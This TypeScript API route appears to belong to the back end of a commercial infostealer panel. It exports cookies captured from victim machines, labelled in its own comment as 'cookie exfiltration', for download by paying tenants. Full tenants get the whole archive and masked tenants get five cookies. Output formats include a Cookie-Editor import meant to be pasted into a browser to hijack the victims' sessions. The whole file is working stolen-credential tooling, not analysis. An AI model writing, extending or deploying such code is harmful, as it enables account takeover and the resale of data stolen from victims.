import { apiUser, json, unauthorized } from "@/lib/api";
import { db } from "@/lib/db";
import { dataOwnerId } from "@/lib/operator";
import { isMasked, fakeCookies } from "@/lib/visibility";
import { cookiesToJson, cookiesToNetscape, type CookieLike } from "@/lib/cookie-format";

export const dynamic = "force-dynamic";

/**
 * Cookie exfiltration download. FULL tenants receive the whole cookie archive, MASKED tenants the
 * five newest real cookies. Only when nothing has been captured yet do we fall back to samples.
 */
export async function GET(req: Request) {
  const user = await apiUser();
  if (!user) return unauthorized();
  const url = new URL(req.url);
  const sessionId = url.searchParams.get("session") || "";
  const raw = url.searchParams.get("format");
  const format = raw === "json" ? "json" : raw === "cookieeditor" ? "cookieeditor" : "netscape";
  const ownerId = await dataOwnerId();
  const masked = isMasked(user);
  const limit = masked ? 5 : 50000;

  const rows = await db.logEntry.findMany({
    where: {
      ownerId,
      category: "cookies",
      ...(sessionId ? { sessionId } : {}),
    },
    include: { session: { select: { hostname: true } } },
    orderBy: { createdAt: "desc" },
    take: limit,
  });

  const seen = new Set<string>();
  const cookies: CookieLike[] = [];
  for (const r of rows) {
    const d = r.data as Record<string, unknown>;
    const key = `${d.domain}|${d.name}`.toLowerCase();
    if (seen.has(key)) continue;
    seen.add(key);
    cookies.push({
      domain: String(d.domain ?? ""),
      name: String(d.name ?? ""),
      value: String(d.value ?? ""),
      path: String(d.path ?? "/"),
      secure: d.secure !== false,
      httpOnly: Boolean(d.httpOnly),
      expires: (d.expires as string | number | undefined) ?? 0,
    });
  }
  if (cookies.length === 0) cookies.push(...(fakeCookies(user.id) as CookieLike[]));
  const host = rows[0]?.session.hostname ?? "emerald";
  const stamp = new Date().toISOString().slice(0, 10);

  // Cookie-Editor / EditThisCookie import shape — paste straight into the extension.
  const body =
    format === "cookieeditor"
      ? JSON.stringify(
          cookies.map((c) => ({
            domain: c.domain ?? "",
            name: c.name ?? "",
            value: c.value ?? "",
            path: c.path || "/",
            secure: c.secure !== false,
            httpOnly: Boolean(c.httpOnly),
            hostOnly: !(c.domain ?? "").startsWith("."),
            sameSite: "no_restriction",
            session: false,
            expirationDate: Number(c.expires ?? 0) || undefined,
          })),
          null,
          2,
        )
      : format === "json"
        ? cookiesToJson(cookies, host)
        : cookiesToNetscape(cookies, host);
  return new Response(body, {
    headers: {
      "content-type": format === "netscape" ? "text/plain; charset=utf-8" : "application/json",
      "content-disposition": `attachment; filename="cookies_${host.replace(/[^\w.-]+/g, "_")}-${stamp}.${format === "netscape" ? "txt" : "json"}"`,
      "cache-control": "no-store",
    },
  });
}
